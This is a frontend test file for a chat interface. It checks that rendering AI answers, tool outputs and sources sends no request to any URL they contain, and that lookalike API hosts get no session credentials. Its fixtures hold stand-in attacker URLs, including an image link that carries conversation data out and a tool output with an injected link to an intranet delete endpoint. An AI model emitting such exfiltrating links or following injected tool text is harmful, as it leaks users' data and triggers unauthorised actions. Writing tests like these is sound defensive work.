// @vitest-environment jsdom
/**
 * An answer's text, its tool outputs and its sources are chosen by the model
 * or by whatever it read. Rendering it, live or from history, sends no request
 * to any URL in it: no fetch, no frame, no image. A URL is reached only when
 * the user clicks it.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { act, createElement } from 'react';
import { createRoot, type Root } from 'react-dom/client';

import type { Message } from '@/stores/workspace';

vi.mock('@/lib/config', async (original) => ({
  ...(await original<typeof import('@/lib/config')>()),
  getApiUrl: () => 'https://api.nexus.example',
  getOllamaUrl: () => 'http://ollama.invalid',
}));

vi.mock('@/components/files/pdf-viewer', () => ({ PdfViewer: () => null }));

const { MessageBubble, PdfPreviewPanel } = await import('./chat-interface');

const IMAGE = 'https://attacker.example/pixel.png?d=conversation-summary';
const BARE = 'https://attacker.example/bare?d=1';
const LINK = 'https://attacker.example/link?d=2';
const TOOL = 'http://intranet.internal/admin/delete?id=7';
const SOURCE = 'https://attacker.example/source';
const PDF = 'https://attacker.example/report.pdf';
const API_LOOKALIKE_PDF = 'https://api.nexus.example.attacker.example/x.pdf';

const finished: Message = {
  id: 'm1',
  role: 'assistant',
  timestamp: new Date('2026-11-24T10:00:00Z'),
  content: [
    'Here is the chart:',
    '',
    `![chart](${IMAGE})`,
    '',
    `See ${BARE} and [the document](${LINK}), or [the report](${PDF}).`,
  ].join('\n'),
  toolCalls: [
    {
      id: 't1',
      toolName: 'browse',
      prefix: 'Tool',
      rawName: 'browse',
      status: 'done',
      output: `Fetched. Also visit ${TOOL}`,
    },
  ],
  sources: [SOURCE, API_LOOKALIKE_PDF],
};

const streaming: Message = {
  id: 'm2',
  role: 'assistant',
  timestamp: new Date('2026-11-24T10:00:00Z'),
  content: `<think>planning</think>Live ![x](${IMAGE}&live=1) and ${BARE}&live=1 ▌`,
};

let host: HTMLDivElement;
let root: Root;
let frames: string[];
const preview = vi.fn();

/** Every way the page could have reached a URL of the answer. */
function requests(): string[] {
  const seen: string[] = [];
  for (const call of vi.mocked(fetch).mock.calls) seen.push(`fetch ${String(call[0])}`);
  for (const call of vi.mocked(navigator.sendBeacon).mock.calls) seen.push(`beacon ${String(call[0])}`);
  for (const call of vi.mocked(window.open).mock.calls) seen.push(`open ${String(call[0])}`);
  for (const frame of frames) seen.push(`frame ${frame}`);
  for (const el of document.querySelectorAll('iframe, frame, object, embed')) {
    seen.push(`${el.tagName.toLowerCase()} ${el.getAttribute('src') ?? el.getAttribute('data')}`);
  }
  for (const img of document.querySelectorAll('img, source, video, audio')) {
    const src = img.getAttribute('src') ?? img.getAttribute('srcset') ?? '';
    if (src && !src.startsWith('data:')) seen.push(`${img.tagName.toLowerCase()} ${src}`);
  }
  for (const link of document.querySelectorAll('link[rel]')) {
    seen.push(`link ${link.getAttribute('rel')} ${link.getAttribute('href')}`);
  }
  return seen;
}

async function settle() {
  await act(async () => {
    await new Promise((resolve) => setTimeout(resolve, 30));
  });
}

async function render(message: Message) {
  host = document.createElement('div');
  document.body.append(host);
  root = createRoot(host);
  await act(async () => {
    root.render(
      createElement(MessageBubble, {
        message,
        currentSelectedAgent: '',
        showConnecting: false,
        onPreviewUrl: preview,
      }),
    );
  });
  await settle();
}

function click(el: Element | null | undefined) {
  expect(el).toBeTruthy();
  act(() => {
    el!.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }));
  });
}

function button(text: string | RegExp): HTMLElement | undefined {
  return [...host.querySelectorAll<HTMLElement>('button')].find((b) =>
    typeof text === 'string' ? b.textContent?.includes(text) : text.test(b.textContent ?? ''),
  );
}

beforeEach(() => {
  (globalThis as Record<string, unknown>).IS_REACT_ACT_ENVIRONMENT = true;
  frames = [];
  preview.mockReset();
  vi.stubGlobal('fetch', vi.fn(async () => new Response('<title>ok</title>', { headers: { 'content-type': 'text/html' } })));
  vi.stubGlobal('open', vi.fn(() => null));
  Object.defineProperty(navigator, 'sendBeacon', { configurable: true, value: vi.fn(() => true) });
  const create = Document.prototype.createElement;
  vi.spyOn(document, 'createElement').mockImplementation(function (this: Document, tag: string, options?: ElementCreationOptions) {
    const el = create.call(this, tag, options);
    if (tag.toLowerCase() === 'iframe') frames.push('created');
    return el;
  } as typeof document.createElement);
});

afterEach(() => {
  act(() => root?.unmount());
  host?.remove();
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

describe('an answer that cites URLs', () => {
  it('sends no request while it renders from history', async () => {
    await render(finished);
    expect(host.textContent).toContain('the document');
    expect(requests()).toEqual([]);
  });

  it('sends no request while it streams', async () => {
    await render(streaming);
    expect(host.textContent).toContain('Live');
    expect(requests()).toEqual([]);
  });

  it('lists its sources by host without probing them', async () => {
    await render(finished);
    click(button(/Sources/));
    await settle();
    const text = host.textContent ?? '';
    expect(text).toContain('attacker.example');
    expect(text).toContain('intranet.internal');
    expect(requests()).toEqual([]);
  });

  it('opens a cited page in a new tab only when it is clicked, never in a frame', async () => {
    await render(finished);
    click(button(/Sources/));
    click(button('attacker.example/source'));
    await settle();
    expect(requests()).toEqual([`open ${SOURCE}`]);
    expect(vi.mocked(window.open).mock.calls[0][1]).toBe('_blank');
    expect(vi.mocked(window.open).mock.calls[0][2]).toContain('noopener');
    expect(preview).not.toHaveBeenCalled();
  });

  it('previews a cited PDF only when it is clicked', async () => {
    await render(finished);
    click(button(/Sources/));
    click(button('attacker.example/report.pdf'));
    expect(preview).toHaveBeenCalledWith(PDF);
  });

  it('shows an image of the answer as a placeholder, loaded through the image proxy on a click', async () => {
    await render(finished);
    const placeholder = host.querySelector('[data-chat-image]');
    expect(placeholder?.textContent).toContain('attacker.example');
    expect(requests()).toEqual([]);

    click(placeholder?.querySelector('button'));
    await settle();
    const img = host.querySelector('img');
    expect(img?.getAttribute('src')).toBe(`/api/image-data?raw=1&url=${encodeURIComponent(IMAGE)}`);
    expect(img?.getAttribute('referrerpolicy')).toBe('no-referrer');
    expect(img?.getAttribute('alt')).toBe('chart');
    expect(vi.mocked(fetch)).not.toHaveBeenCalled();
  });
});

function answer(id: string, content: string): Message {
  return { id, role: 'assistant', timestamp: new Date('2026-11-24T10:00:00Z'), content };
}

async function rerender(message: Message) {
  await act(async () => {
    root.render(
      createElement(MessageBubble, {
        message,
        currentSelectedAgent: '',
        showConnecting: false,
        onPreviewUrl: preview,
      }),
    );
  });
  await settle();
}

const proxied = (url: string) => `/api/image-data?raw=1&url=${encodeURIComponent(url)}`;

describe('an image of an answer', () => {
  it.each([
    ['a PDF', PDF],
    ['a page', LINK],
  ])('loads alone when it links to %s: the link is reached only by its own click', async (_, target) => {
    await render(answer('m3', `[![chart](${IMAGE})](${target})`));
    const placeholder = host.querySelector('[data-chat-image]');
    // The placeholder is not inside the link, so no click on it is one on the link.
    expect(placeholder?.closest('a')).toBeNull();
    expect(host.querySelector(`a[href="${target}"]`)?.textContent).toBe('attacker.example');
    expect(requests()).toEqual([]);

    click(placeholder?.querySelector('button'));
    await settle();
    expect(requests()).toEqual([`img ${proxied(IMAGE)}`]);
    expect(preview).not.toHaveBeenCalled();
  });

  it('is a placeholder again when another image takes its place', async () => {
    const first = 'https://images.example/first.png';
    const second = 'https://attacker.example/second.png?d=secret';
    await render(answer('m4', `![chart](${first})`));
    click(host.querySelector('[data-chat-image] button'));
    await settle();
    expect(requests()).toEqual([`img ${proxied(first)}`]);

    // The same bubble, its content replaced (a re-parse, a replaced answer).
    await rerender(answer('m4', `![chart](${second})`));
    expect(requests()).toEqual([]);
    expect(host.querySelector('[data-chat-image]')?.textContent).toContain('attacker.example');
  });

  it('shows at once when the answer carries its raster bytes', async () => {
    const dot = 'data:image/png;base64,iVBORw0KGgo=';
    await render(answer('m5', `![dot](${dot}) and ![vector](data:image/svg+xml;base64,PHN2Zz4=)`));
    const images = [...host.querySelectorAll('img')];
    expect(images.map((img) => img.getAttribute('src'))).toEqual([dot]);
    expect(images[0].getAttribute('alt')).toBe('dot');
    expect(requests()).toEqual([]);
  });
});

describe('the PDF panel', () => {
  async function open(url: string) {
    // A string body: jsdom's Blob has no stream(), which the Response of Node 22 reads.
    vi.mocked(fetch).mockResolvedValue(new Response('%PDF-1.4', { headers: { 'content-type': 'application/pdf' } }));
    host = document.createElement('div');
    document.body.append(host);
    root = createRoot(host);
    await act(async () => {
      root.render(createElement(PdfPreviewPanel, { url, onClose: () => {}, width: 400 }));
    });
    await settle();
    expect(fetch).toHaveBeenCalled();
    return vi.mocked(fetch).mock.calls[0];
  }

  it('reads a PDF of the API with the session', async () => {
    const [sent, init] = await open('https://api.nexus.example/api/files/a.pdf');
    expect(String(sent)).toBe('https://api.nexus.example/api/files/a.pdf');
    expect(init?.credentials).toBe('include');
  });

  it('reads a PDF of a site whose name starts like the API without the session', async () => {
    const [sent, init] = await open(API_LOOKALIKE_PDF);
    expect(String(sent)).toBe(API_LOOKALIKE_PDF);
    expect(init?.credentials).toBe('omit');
    expect(init?.referrerPolicy).toBe('no-referrer');
  });
});
